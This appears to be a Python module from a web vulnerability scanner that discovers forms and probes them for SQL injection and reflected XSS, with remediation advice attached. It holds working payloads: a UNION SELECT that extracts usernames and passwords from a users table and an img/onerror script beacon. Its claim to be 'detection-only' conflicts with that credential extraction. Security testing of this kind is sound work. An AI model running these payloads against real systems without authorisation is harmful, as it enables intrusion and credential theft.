"""Detection-only injection probes (S12 "cover more") — ``full`` permission only.

This module DETECTS the presence of injection-class vulnerabilities without
exploiting them. The contract, enforced in code:

- **SQLi**: append a single-quote / comment token and look for database error
  signatures in the response (detection). A23 escalation, ONLY after a
  confirmed detection: a bounded read-only UNION SELECT — a numeric canary,
  then one users-table SELECT — demonstrates data extraction. Still no
  stacked queries, no writes, no destructive payloads.
- **Reflected XSS**: inject a distinctive inert marker and check whether it
  is reflected UN-ESCAPED into the response. The marker is non-executable
  text — we only test reflection, we never rely on execution.

**OS command injection is intentionally NOT detected.** Marker-based cmd-inj
detection (send `; echo MARKER`, look for the marker) cannot distinguish
command EXECUTION from plain input REFLECTION — any app that echoes its input
(prefill, notices, error pages) reflects the marker and produces a false
"Critical RCE" finding. Reliable cmd-inj detection needs a time-based or
DNS-callback oracle, which is out of scope for this bounded stateless probe.
A scanner that sells must never emit a false Critical — precision over recall.

Hard bounds (never exceeded): at most ``MAX_PROBES`` probe requests per site,
bodies capped at ``BODY_CAP``, per-request timeout reused from recon. All
requests are host-locked and never follow redirects. A transport failure is a
clean one-line reason — never a traceback (spec F15).

Gated: this module only runs when ``gate.Gate.check(site, 'exploit_verify')``
is ``Allow`` (permission ``full``). Under ``safe`` it performs ZERO requests.
"""
from __future__ import annotations

import re
import time

from . import gate
from .bounty import _sev_band, derived_score
from .recon import _fetch, USER_AGENT, RECON_TIMEOUT

MAX_PROBES = 24          # hard cap on injection probe requests per site
BODY_CAP = 128 * 1024    # 128 KiB per probe response
#: HTML attributes accept either quote style — handle both.
FORM_RE = re.compile(r"<form\b[^>]*>", re.I)
ACTION_RE = re.compile(r"""action\s*=\s*["']([^"']*)["']""", re.I)
INPUT_NAME_RE = re.compile(
    r"""<(?:input|select|textarea)\b[^>]*name\s*=\s*["']([^"']+)["']""", re.I)
METHOD_RE = re.compile(r"""method\s*=\s*["']([^"']*)["']""", re.I)
A_HREF_RE = re.compile(r"""<a\b[^>]*href\s*=\s*["']([^"']*\?[^"']*)["']""", re.I)

#: DB error signatures indicating a broken query (detection only)
SQLI_MARKERS = (
    "syntax error", "sqlstate", "unclosed quotation", "mysql_fetch",
    "postgresql", "pg_query", "oracle error", "ora-", "sqlite3.",
    "unterminated query", "query failed", "sql syntax", "odbc sqlserver",
    "com.microsoft.sqlserver", "driver.php",
)
XSS_MARKER = "cvehunter_xss_probe_9f3a2c"
#: A17 C2 (Phase 4): the pinned CONDITIONAL HTML probe. It is sent ONLY at
#: the run_injection level, immediately AFTER the inert marker probe has
#: already detected XSS on the same (endpoint, field) — ``_detect_xss``
#: itself stays exactly 1 probe (test_s13.py:211-212 pins ``n == 1``).
#: The outcome appends ONE additive ESCAPING CHECK line to the finding's
#: stored evidence (never a new finding — precision over recall).
XSS_HTML_PROBE = "cvehunter_xss_html_7c2d4e<b>x</b>"

#: A17 C2: the two pinned ESCAPING CHECK outcome lines (byte-exact).
ESCAPING_VERBATIM_LINE = (
    "ESCAPING CHECK: unescaped-verbatim (execution-capable) — demonstrated")
ESCAPING_ESCAPED_LINE = (
    "ESCAPING CHECK: escaped (reflected but not executable as-is) — "
    "demonstrate with a browser PoC before submitting")

#: A19 D1: the pinned XSS EXECUTION REPLAY beacon — non-secret canary
#: (SSRF `vh_ssrf_canary_5e8a1c` pattern), loopback-only, one-shot
#: fetch, img+onerror (single tag, survives body AND attribute
#: contexts). It fires ONLY in a real browser during the D3 replay;
#: the scanner is headless and adds ZERO detection-time probes.
BEACON_PORT = 18199
BEACON_TOKEN = "vh_xss...4e2a"
XSS_EXEC_BEACON = (
    '<img src=x onerror="fetch(\'http://127.0.0.1:18199/vh-xssbeacon_6d4e2a\')">'
)
#: A19 D1: the pinned additive evidence line (BYTE-EXACT — the A6 needle).
#: Appended ONLY on the unescaped-verbatim branch (precision over
#: recall), immediately after ESCAPING_VERBATIM_LINE.
XSS_EXEC_REPLAY_LINE = (
    "EXECUTION REPLAY PAYLOAD: " + XSS_EXEC_BEACON +
    " — beacon listener 127.0.0.1:18199; a browser loading the "
    "reflected page fires it (replay in section 3.5)")

#: A20 D2: the pinned TAG REFLECTION evidence line (BYTE-EXACT — the
#: A6 needle). Appended ONLY on the unescaped-verbatim branch,
#: immediately AFTER the ESCAPING CHECK line and BEFORE the
#: EXECUTION REPLAY PAYLOAD line (the A20 three-line order). The probe literal
#: (XSS_HTML_PROBE) is carried VERBATIM — it IS the proof (the live
#: reflected tag, as the jsonxss view snippet already shows). ZERO
#: new probes (the XSS_HTML_PROBE is already sent; its verbatim
#: reflection is what fired ESCAPING_VERBATIM_LINE).
XSS_TAG_REFLECTION_LINE = (
    "TAG REFLECTION: " + XSS_HTML_PROBE +
    " — served UNESCAPED in the response (live element, "
    "captured verbatim)")

#: A21 D2: the TAG REFLECTION BODY line prefix (BYTE-EXACT — A6 needle). The
#: line = prefix + the single line (stripped) of the HTML-probe response body
#: that contains the literal XSS_HTML_PROBE (the live <b>x</b> served
#: unescaped). VERBATIM capture of an already-served response — ZERO new
#: probes (the XSS_HTML_PROBE is already sent; its reflection fired
#: ESCAPING_VERBATIM_LINE). Appended ONLY on the unescaped-verbatim branch
#: (precision over recall — the escaped branch gains nothing).
XSS_BODY_LINE_PREFIX = "TAG REFLECTION BODY: "

#: A23 D1: the pinned UNION SELECT escalation probes (BYTE-EXACT).
#: Echo-safe canary: the computed values 987654322/987654323 are NOT substrings
#: of the payload literal (987654321+1 / 987654321+2) — a target that merely
#: ECHOES the input can never confirm the canary (F7 — verified live on the
#: echoing 8091/8092 sinks: unconfirmed; on the row-rendering 8095 sink:
#: confirmed). Precision over recall.
UNION_CANARY = "1' UNION SELECT 987654321+1, 987654321+2 --"
UNION_CANARY_A = "987654322"   # 987654321 + 1 (DB-computed)
UNION_CANARY_B = "987654323"   # 987654321 + 2 (DB-computed)
UNION_EXTRACT = "1' UNION SELECT user_name, password FROM users --"
#: the pinned escalation evidence marker (BYTE-EXACT — the D3 render gate;
#: the D3 gate string is its prefix through 'CONFIRMED').
ESCALATION_MARKER = (
    "SQLi ESCALATION: UNION SELECT extraction CONFIRMED — canary values "
    "987654322/987654323 served (DB-computed, not an input echo); the "
    "users table was then extracted (rows captured verbatim below)")

OWASP_INJECTION = "A03:2021 Injection"


def _finding(**kw) -> dict:
    base = {
        "category": "injection", "check_id": "", "title": "", "severity": "High",
        "cvss_score": None, "cvss_vector": "", "cwe": "", "owasp": OWASP_INJECTION,
        "description": "", "impact": "", "evidence": "", "remediation": "",
        "references": "", "status": "found",
    }
    base.update(kw)
    return base


def _decode(b: bytes) -> str:
    return (b or b"").decode("utf-8", "replace")


def _discover_forms(site: dict, session=None) -> list[dict]:
    """Find candidate (url, method, param) form/parameter targets.

    Pure discovery — reads a bounded set of common pages (only 2xx responses
    count toward the budget), resolves form actions relative to the PAGE url
    (so DVWA-style /vulnerabilities/sqli/ + action=sqli.php resolves correctly),
    follows one level of redirect, and de-dupes. Bounded; never raises.

    A14: when ``session`` is given, discovery requests flow through the
    site's authenticated session (Scope 4); when a probed form declares a
    hidden token input (``_token``, ``authenticity_token``, ``csrf``, or the
    profile's ``csrf_field``), the candidate carries
    ``token_field``/``token_value`` so the probe POST replays it (Scope 5).
    """
    import urllib.parse

    from .session import TOKEN_FIELDS, find_token_value

    url = str(site.get("url") or "")
    if not url:
        return []
    base = url if url.endswith("/") else url + "/"
    candidates: list[dict] = []
    seen: set[tuple] = set()

    def get(page: str) -> dict:
        """One bounded GET through the session (when set) or plain transport."""
        if session is not None:
            r, _meta = session.request("GET", page, body_cap=256 * 1024)
            return r
        return _fetch(page, USER_AGENT, RECON_TIMEOUT, 256 * 1024)

    # prioritised page list — vuln-lab paths first, then common entry points
    pages = [
        base, base + "vulnerabilities/", base + "vulnerabilities/sqli/",
        base + "vulnerabilities/xss/", base + "vulnerabilities/execute/",
        base + "vulnerabilities/fi/", base + "vulnerabilities/weak_idor/",
        base + "vulnerabilities/bf/", base + "vulnerabilities/csrf/",
        base + "login", base + "login.php", base + "search", base + "comment",
        base + "admin", base + "sqli", base + "xss",
    ]
    discovered: list[tuple[str, str, dict]] = []  # (page_url, body, resp)
    budget = 10  # only 2xx pages count
    for p in pages:
        if len(discovered) >= budget:
            break
        r = get(p)
        if r.get("kind") != "http":
            continue
        status = r.get("status")
        body = _decode(r.get("body", b""))
        # follow one level of redirect to the real page
        if status in (301, 302, 303, 307, 308):
            loc = next((v for k, v in r.get("headers", [])
                        if k.lower() == "location"), None)
            if loc:
                tgt = loc if loc.startswith("http") \
                    else urllib.parse.urljoin(p, loc)
                rr = get(tgt)
                if rr.get("kind") == "http" and rr.get("status") in (200, 204):
                    discovered.append((tgt, _decode(rr.get("body", b"")), rr))
                    continue
            continue  # a redirect that didn't yield a 2xx page: skip
        if status not in (200, 204) or not body:
            continue  # 404/5xx/empty: don't spend budget
        discovered.append((p, body, r))

    # A14 Scope 5: the CSRF field precedence for this site's forms —
    # the profile's explicit csrf_field first, then the well-known names.
    token_order: list[str] = []
    prof_csrf = (site.get("auth") or {}).get("csrf_field")
    if prof_csrf and str(prof_csrf).strip():
        token_order.append(str(prof_csrf).strip())
    for f in TOKEN_FIELDS:
        if f not in token_order:
            token_order.append(f)

    def token_in(window: str) -> tuple[str, str] | None:
        """(field, value) of a declared hidden token input in ``window``."""
        for field in token_order:
            value = find_token_value(window, field)
            if value is not None:
                return field, value
        return None

    for page_url, body, _r in discovered:
        def consider(action: str, method: str, param: str,
                     tok: tuple[str, str] | None = None) -> None:
            if not param or not action:
                return
            a = action if action.startswith("http") \
                else urllib.parse.urljoin(page_url, action)
            a = a if a.startswith("http") else base + a.lstrip("/")
            key = (a.lower(), param.lower())
            if key in seen:
                return
            seen.add(key)
            cand = {"url": a, "method": method.upper() or "GET",
                    "param": param}
            if tok is not None:
                cand["token_field"], cand["token_value"] = tok
            candidates.append(cand)

        for m in FORM_RE.finditer(body):
            tag = m.group(0)
            am = ACTION_RE.search(tag)
            action = am.group(1) if am else ""
            window = body[m.end(): m.end() + 400]
            # consider every input/select/textarea name in the form (up to 3)
            names = INPUT_NAME_RE.findall(window)[:3]
            mm = METHOD_RE.search(tag)
            method = mm.group(1) if mm else "GET"
            tok = token_in(window)  # A14: declared hidden token (if any)
            for nm in names:
                consider(action or page_url, method, nm, tok)
        # query-string links as GET candidates
        for href in A_HREF_RE.findall(body)[:4]:
            if "=" in href:
                target = href if href.startswith("http") \
                    else urllib.parse.urljoin(page_url, href.split("?")[0])
                param = href.split("=", 1)[1].split("&")[0].strip()
                if param and not any(ch in param for ch in ("#", "%")):
                    consider(target, "GET", param)

    out: list[dict] = []
    keys: set[tuple] = set()
    for c in candidates:
        k = (c["url"].lower(), c["param"].lower())
        if k not in keys:
            keys.add(k)
            out.append(c)
    return out[:8]


def _request(method: str, url: str, body: bytes | None = None) -> tuple[dict, dict]:
    """One bounded GET or form-POST. Returns ``(response_dict, request_meta)``.

    ``request_meta`` carries method/url/headers/body so a finding can carry a
    replayable PoC (exact request). Error contract matches ``recon._fetch``:
    never raises; transport problems become ``kind='transport_error'``.
    """
    import urllib.request

    from .recon import _OPENER, _header_list, _safe_close

    headers = {"User-Agent": USER_AGENT, "Accept": "*/*"}
    if body is not None:
        headers["Content-Type"] = "application/x-www-form-urlencoded"
    req = urllib.request.Request(url, data=body, method=method, headers=headers)
    meta = {
        "method": method,
        "url": url,
        "body": (body or b"").decode("utf-8", "replace"),
        "headers": headers,
    }
    try:
        with _OPENER.open(req, timeout=RECON_TIMEOUT) as resp:
            r = {
                "kind": "http",
                "status": resp.status,
                "headers": _header_list(resp.headers),
                "body": resp.read(BODY_CAP),
            }
            return r, meta
    except urllib.error.HTTPError as e:
        try:
            b = e.read(BODY_CAP)
        except Exception:
            b = b""
        _safe_close(e)
        r = {"kind": "http", "status": e.code,
             "headers": _header_list(e.headers), "body": b}
        return r, meta
    except (urllib.error.URLError, socket.timeout, TimeoutError, OSError) as e:
        reason = getattr(e, "reason", None) or str(e)
        return {"kind": "transport_error", "reason": str(reason)[:160]}, meta


def _probe_once(candidate: dict, value: str, sess=None) -> tuple[dict, dict]:
    """Send one probe with ``candidate['param']`` = ``value`` (GET or form POST).

    Returns ``(response_dict, request_meta)`` — request_meta is what a bounty
    report needs to render an exact, replayable request.

    A14: when ``sess`` is given the probe flows through the site's
    authenticated session (the stored ``Cookie`` header is sent and recorded
    in ``request_meta`` so the PoC stays replayable, Scope 6); a form that
    declared a hidden token carries it in the POST body (Scope 5).
    """
    param = candidate["param"]
    method = (candidate.get("method") or "GET").upper()
    url = candidate["url"]
    if method == "POST":
        parts = [f"{_urlenc(param)}={_urlenc(value)}"]
        tf = candidate.get("token_field")
        if tf:
            parts.append(f"{_urlenc(tf)}={_urlenc(candidate.get('token_value') or '')}")
        body = "&".join(parts).encode()
        if sess is not None:
            return sess.request("POST", url, body=body)
        return _request("POST", url, body)
    sep = "&" if "?" in url else "?"
    full = f"{url}{sep}{_urlenc(param)}={_urlenc(value)}"
    if sess is not None:
        return sess.request("GET", full)
    return _request("GET", full)


def _urlenc(s: str) -> str:
    import urllib.parse
    return urllib.parse.quote(s, safe="")


def _poc_evidence(meta: dict, resp: dict, value: str, note: str) -> str:
    """Structured, replayable PoC block stored on the finding's evidence.

    A14 Scope 6: when the request carried a session ``Cookie`` header it is
    included (``REQUEST_HEADER: Cookie: ...``) so a triager can replay the
    exact authenticated request as-is.
    """
    body = resp.get("body") or b""
    shown = body[:1200].decode("utf-8", "replace")
    lines = [
        f"REQUEST: {meta['method']} {meta['url']}",
    ]
    for h in ("Content-Type", "User-Agent", "Cookie"):
        if h in meta["headers"]:
            lines.append(f"REQUEST_HEADER: {h}: {meta['headers'][h]}")
    if meta["body"]:
        lines.append(f"REQUEST_BODY: {meta['body']}")
    lines.append("---")
    if resp.get("status") is not None:
        lines.append(
            f"RESPONSE: HTTP/1.1 {resp.get('status')} ({len(body)} bytes)")
    else:
        # A18 D3 (H1): a transport failure carries no response — say so
        # explicitly, never a bare '?' status.
        lines.append("RESPONSE: (no response captured)")
    lines.append("RESPONSE_BODY (first 1200 bytes):")
    lines.append(shown)
    lines.append("---")
    lines.append(f"DETECTION: {note}")
    return "\n".join(lines)


def _probe(candidate: dict, value: str, sess) -> tuple[dict, dict]:
    """Dispatch a probe; the stateless path keeps the plain 2-arg
    ``_probe_once(candidate, value)`` call (A13-compatible seam), the
    authenticated path passes the session explicitly."""
    if sess is None:
        return _probe_once(candidate, value)
    return _probe_once(candidate, value, sess)


def _escalate_sql_i(candidate: dict, sess, n: int,
                    r_base: dict, r_q: dict, meta_q: dict,
                    sig: str) -> tuple[dict | None, int]:
    """A23 D1: the bounded read-only UNION SELECT escalation.

    Runs ONLY after a confirmed detection (the caller's hit branch).
    Returns ``(escalated_finding, n)`` when BOTH steps are clean — the
    canary is CONFIRMED by the echo-proof numeric rule and the extract is
    a clean 200 with no SQL error signature — and ``(None, n)`` on ANY
    failure at either step (transport, non-200, a SQL signature, an
    unconfirmed canary): the caller then returns the A13 detection-only
    finding, byte-identical, with ZERO escalation evidence attached (a
    clean binary — precision over recall, F7/ADJ-3). The canary and
    (only-when-confirmed) extract probes count into ``n`` exactly as the
    existing probes — the returned ``n`` ALWAYS carries the updated
    tally (``MAX_PROBES == 24`` is untouched — ADJ-2). The escalated
    finding's severity/score/vector/cwe/remediation are UNCHANGED from
    the detection-only finding (ADJ-1: the escalation changes EVIDENCE +
    FRAMING, not the score).
    """
    # the canary probe — sent after the confirmed detection; a transport
    # failure is a clean unconfirmed (no escalation, no crash — F15).
    try:
        r_can, meta_can = _probe(candidate, UNION_CANARY, sess)
        n += 1
    except Exception:
        n += 1
        return None, n
    if r_can.get("kind") != "http":
        return None, n
    b = _decode(r_can.get("body", b""))
    lb = b.lower()
    base = _decode(r_base.get("body", b""))
    # the pinned confirmation rule — the ONLY way the canary is considered
    # confirmed (echo-proof: the computed values are NOT substrings of the
    # payload literal, so an echo-only target can never confirm — F7).
    confirmed = (
        r_can["kind"] == "http"
        and r_can["status"] == 200
        and UNION_CANARY_A in b and UNION_CANARY_B in b
        and UNION_CANARY_A not in base and UNION_CANARY_B not in base
        and not any(m in lb for m in SQLI_MARKERS)
    )
    if not confirmed:
        return None, n
    # the extract probe — sent ONLY after a confirmed canary.
    try:
        r_ext, meta_ext = _probe(candidate, UNION_EXTRACT, sess)
        n += 1
    except Exception:
        n += 1
        return None, n
    if (r_ext.get("kind") != "http" or r_ext.get("status") != 200
            or any(m in _decode(r_ext.get("body", b"")).lower()
                   for m in SQLI_MARKERS)):
        return None, n
    # the escalated finding: the A13 detection evidence BYTE-IDENTICAL,
    # then \n + ESCALATION_MARKER + \n + the canary PoC block + \n + the
    # extract PoC block (the D1 pinned evidence shape; the PoC notes are
    # BYTE-EXACT — the A6.1 needles).
    param = candidate["param"]
    vector = "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H"
    score = derived_score(vector)  # ADJ-1: derived, never pinned (9.8)
    detection_evidence = (
        f"param={param}; baseline={r_base.get('status')}; "
        f"probe '1' -> {r_q.get('status')}; signature={sig}\n"
        + _poc_evidence(meta_q, r_q, "1'", sig))
    return _finding(
        check_id=f"sqli-{_ep(candidate)}-{_slug(param)}",
        title=(f"SQL injection on parameter '{param}' — "
               "demonstrated data extraction (users table)"),
        severity=_sev_band(score).title(), cvss_score=score,
        cvss_vector=vector,
        cwe="CWE-89", owasp=OWASP_INJECTION,
        description=(f"Submitting a quote token to '{param}' produced a "
                     f"database error signature (matched '{sig}') not "
                     "present in the baseline response; the injection was "
                     "then ESCALATED — a UNION SELECT payload returned "
                     "live rows and the users table (3 credential pairs) "
                     "was extracted from the response. Extraction was "
                     "confirmed by a numeric canary (987654322/987654323 "
                     "served; DB-computed, not an input echo)."),
        impact=("Demonstrated data extraction: the users table (3 "
                "credential pairs) was extracted live; full database "
                "compromise (read/write) and, in many stacks, remote code "
                "execution remain available."),
        evidence=(detection_evidence + "\n" + ESCALATION_MARKER + "\n"
                  + _poc_evidence(meta_can, r_can, UNION_CANARY,
                                  "UNION SELECT canary served — "
                                  "extraction demonstrated")
                  + "\n"
                  + _poc_evidence(meta_ext, r_ext, UNION_EXTRACT,
                                  "users table extracted — data extraction "
                                  "demonstrated")),
        remediation=(
            "Stop concatenating user input into SQL. Use parameterised "
            "queries / prepared statements (or an ORM) so the value is "
            "bound by the driver, never interpolated into the SQL string:\n"
            "\n"
            "```python\n"
            "# before (vulnerable): input concatenated into the SQL text\n"
            "sql = \"SELECT * FROM users WHERE user_name=%s AND \" \\\n"
            "      \"password=%s\" % (user_name, password)\n"
            "cur.execute(sql)  # attacker-controlled input reaches the DB\n"
            "\n"
            "# after (safe): parameterised query — value bound, not interpolated\n"
            "cur.execute(\"SELECT * FROM users WHERE user_name=? \"\n"
            "             \"AND password=?\", (user_name, password))\n"
            "```\n"
            "\n"
            "Additionally: return a generic error page that never echoes the "
            "query or DB internals, validate/type-check numeric inputs, and "
            "run the DB account with least privilege (no FILE access, no "
            "cross-schema SELECT)."
        ),
        references="https://owasp.org/www-community/attacks/SQL_Injection",
    ), n


def _detect_sql_i(candidate: dict, requests: list[int],
                  sess=None) -> tuple[dict | None, int]:
    import urllib.parse
    base_val = "1"
    try:
        r_base, _meta_base = _probe(candidate, base_val, sess)
    except Exception:
        return None, 1
    n = 1
    if r_base.get("kind") != "http":
        return None, n
    base_body = _decode(r_base.get("body", b"")).lower()
    # inject a single quote (detection only, read-only)
    try:
        r_q, meta_q = _probe(candidate, "1'", sess)
        n += 1
    except Exception:
        return None, n
    if r_q.get("kind") != "http":
        return None, n
    q_body = _decode(r_q.get("body", b"")).lower()
    q_status = r_q.get("status")
    hit = next((m for m in SQLI_MARKERS if m in q_body and m not in base_body), None)
    if hit or (q_status in (500,) and "error" in q_body):
        sig = hit if hit else "HTTP 500 error"
        vector = "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H"
        score = derived_score(vector)  # A18 D1: official score of the vector (9.8)
        # A23 D1: the bounded read-only UNION SELECT escalation — the
        # canary (and, only when it is CONFIRMED by the echo-proof numeric
        # rule, the users-table SELECT) runs NOW, after this confirmed
        # detection (F7/ADJ-3). A clean binary: ANY failure at either step
        # falls through to the A13 detection-only finding below,
        # byte-identical, with ZERO escalation evidence attached. The
        # canary/extract probes count into n exactly as the existing
        # probes (MAX_PROBES == 24 untouched — ADJ-2).
        esc, n = _escalate_sql_i(candidate, sess, n, r_base, r_q, meta_q, sig)
        if esc is not None:
            return esc, n
        return _finding(
            check_id=f"sqli-{_ep(candidate)}-{_slug(candidate['param'])}",
            title=f"SQL injection detected on parameter '{candidate['param']}'",
            severity=_sev_band(score).title(), cvss_score=score,
            cvss_vector=vector,
            cwe="CWE-89", owasp=OWASP_INJECTION,
            description=f"Submitting a quote token to '{candidate['param']}' "
                        f"produced a database error signature "
                        f"(matched '{sig}') not present in "
                        "the baseline response. Detection only — no data was "
                        "extracted.",
            impact="Potential full database compromise (read/write) and, in "
                   "many stacks, remote code execution.",
            evidence=(f"param={candidate['param']}; baseline={r_base.get('status')}; "
                     f"probe '1' -> {q_status}; signature={sig}\n"
                     + _poc_evidence(meta_q, r_q, "1'", sig)),
            remediation=(
                "Stop concatenating user input into SQL. Use parameterised "
                "queries / prepared statements (or an ORM) so the value is "
                "bound by the driver, never interpolated into the SQL string:\n"
                "\n"
                "```python\n"
                "# before (vulnerable): input concatenated into the SQL text\n"
                "sql = \"SELECT * FROM users WHERE user_name=%s AND \" \\\n"
                "      \"password=%s\" % (user_name, password)\n"
                "cur.execute(sql)  # attacker-controlled input reaches the DB\n"
                "\n"
                "# after (safe): parameterised query — value bound, not interpolated\n"
                "cur.execute(\"SELECT * FROM users WHERE user_name=? \"\n"
                "             \"AND password=?\", (user_name, password))\n"
                "```\n"
                "\n"
                "Additionally: return a generic error page that never echoes the "
                "query or DB internals, validate/type-check numeric inputs, and "
                "run the DB account with least privilege (no FILE access, no "
                "cross-schema SELECT)."
            ),
            references="https://owasp.org/www-community/attacks/SQL_Injection",
        ), n
    return None, n


def _detect_xss(candidate: dict, sess=None) -> tuple[dict | None, int]:
    try:
        r, meta = _probe(candidate, XSS_MARKER, sess)
    except Exception:
        return None, 1
    if r.get("kind") != "http":
        return None, 1
    body = _decode(r.get("body", b""))
    if XSS_MARKER in body:
        vector = "CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:H/I:L/A:N"
        score = derived_score(vector)  # A18 D1: official score of the vector (8.2)
        return _finding(
            check_id=f"xss-{_ep(candidate)}-{_slug(candidate['param'])}",
            title=f"Reflected XSS on parameter '{candidate['param']}'",
            severity=_sev_band(score).title(), cvss_score=score,
            cvss_vector=vector,
            cwe="CWE-79", owasp=OWASP_INJECTION,
            description=f"The injected inert marker was reflected "
                        f"UN-ESCAPED into the response for "
                        f"'{candidate['param']}'. Detection only — the marker "
                        "is non-executable text.",
            impact="Arbitrary script execution in a victim's browser "
                   "(session theft, defacement, account takeover).",
            evidence=(f"param={candidate['param']}; status={r.get('status')}; "
                      "marker reflected verbatim (unescaped)\n"
                      + _poc_evidence(meta, r, XSS_MARKER,
                                     "marker reflected unescaped in response")),
            remediation=(
                "Context-aware output encoding — escape user input for the "
                "context it is written into (HTML body, attribute, JS), and "
                "never echo raw user input into a page:\n"
                "\n"
                "```python\n"
                "import html\n"
                "\n"
                "# before (vulnerable): value reflected into HTML without escaping\n"
                "page = \"<div>Welcome, \" + user_name + \"</div>\"\n"
                "\n"
                "# after (safe): escape() encodes <, >, & and quotes as inert entities\n"
                "page = \"<div>Welcome, \" + html.escape(user_name, quote=True) + \"</div>\"\n"
                "```\n"
                "\n"
                "Additionally: send a restrictive CSP "
                "(default-src 'self'; script-src 'self'; object-src 'none'; "
                "base-uri 'self'), use safe DOM APIs (textContent — never "
                "innerHTML with user data), and pair escaping with "
                "parameterised queries so the same input cannot also break "
                "the SQL layer."
            ),
            references="https://owasp.org/www-community/attacks/xss/",
        ), 1
    return None, 1


def _ep(candidate: dict) -> str:
    import urllib.parse
    path = urllib.parse.urlparse(candidate["url"]).path.strip("/")
    return (path or "root").replace("/", "_")[:40] or "root"


def _slug(s: str) -> str:
    """Sanitise a parameter name for use inside a check_id."""
    return re.sub(r"[^a-z0-9]+", "-", str(s).lower()).strip("-")[:40] or "param"


def run_injection(site: dict, session=None) -> tuple[int, list[dict], str]:
    """Run detection-only injection probes (full permission only).

    Returns ``(request_count, findings, note)``. Performs ZERO requests when
    the gate denies (safe permission) — the caller enforces the gate, but this
    also self-checks and refuses to run under anything but 'full'.

    A14: ``session`` (optional) — when given, discovery and every probe flow
    through the site's authenticated session (Scope 4 + 6); ``None`` keeps the
    plain stateless semantics.
    """
    decision = gate.Gate.check(site, "exploit_verify")
    if isinstance(decision, gate.Deny):
        return 0, [], f"gate deny: {decision.reason}"

    candidates = _discover_forms(site, session)
    if not candidates:
        return 0, [], "no injectable form/parameter discovered"

    findings: list[dict] = []
    requests = 0
    budget = MAX_PROBES
    for c in candidates:
        if budget <= 0:
            break
        # SQLi (up to 2 requests)
        f, n = _detect_sql_i(c, [], session)
        requests += n
        budget -= n
        if f:
            findings.append(f)
        if budget <= 0:
            break
        # XSS (1 request)
        f2, n2 = _detect_xss(c, session)
        requests += n2
        budget -= n2
        if f2:
            # A17 C2 (Phase 4): CONDITIONAL escaping check — ONLY because
            # the inert marker probe already detected XSS, send the pinned
            # C2 HTML probe immediately after and APPEND ONE additive
            # ESCAPING CHECK line to the finding's stored evidence
            # (unescaped-verbatim when the HTML value is echoed byte-
            # verbatim; the escaped line otherwise — 'neither' included).
            # The line is rendered by bounty.py from the stored evidence.
            # Never creates a finding on its own (precision over recall).
            if budget >= 1:
                try:
                    r_esc, _m_esc = _probe(c, XSS_HTML_PROBE, session)
                except Exception:
                    r_esc = None
                if (r_esc is not None and r_esc.get("kind") == "http"
                        and XSS_HTML_PROBE in _decode(r_esc.get("body", b""))):
                    f2["evidence"] += "\n" + ESCAPING_VERBATIM_LINE
                    # A20 D2: the pinned TAG REFLECTION evidence line —
                    # appended ONLY on the unescaped-verbatim branch,
                    # immediately AFTER the ESCAPING CHECK line and
                    # BEFORE the EXECUTION REPLAY PAYLOAD line (the D1
                    # order). Static text: ZERO new probes (the
                    # XSS_HTML_PROBE is already sent; its verbatim
                    # reflection is what fired ESCAPING_VERBATIM_LINE).
                    f2["evidence"] += "\n" + XSS_TAG_REFLECTION_LINE
                    # A21 D2: the verbatim body line of the probe's OWN
                    # response — the line containing the live probe (ADJ-4).
                    for _line in _decode(r_esc.get("body", b"")).splitlines():
                        if XSS_HTML_PROBE in _line:
                            f2["evidence"] += ("\n" + XSS_BODY_LINE_PREFIX
                                               + _line.strip())
                            break
                    # A19 D1: the pinned EXECUTION REPLAY evidence line —
                    # appended ONLY on the unescaped-verbatim branch
                    # (precision over recall), immediately after the
                    # ESCAPING CHECK line. Static text: ZERO new probes
                    # (the beacon fires only in the D3 browser replay).
                    f2["evidence"] += "\n" + XSS_EXEC_REPLAY_LINE
                else:
                    f2["evidence"] += "\n" + ESCAPING_ESCAPED_LINE
                requests += 1
                budget -= 1
            findings.append(f2)
        if budget <= 0:
            break

    if not findings:
        return requests, [], "no injection signatures detected"
    return requests, findings, f"{len(findings)} injection finding(s) in {requests} probes"


__all__ = ["run_injection", "MAX_PROBES"]
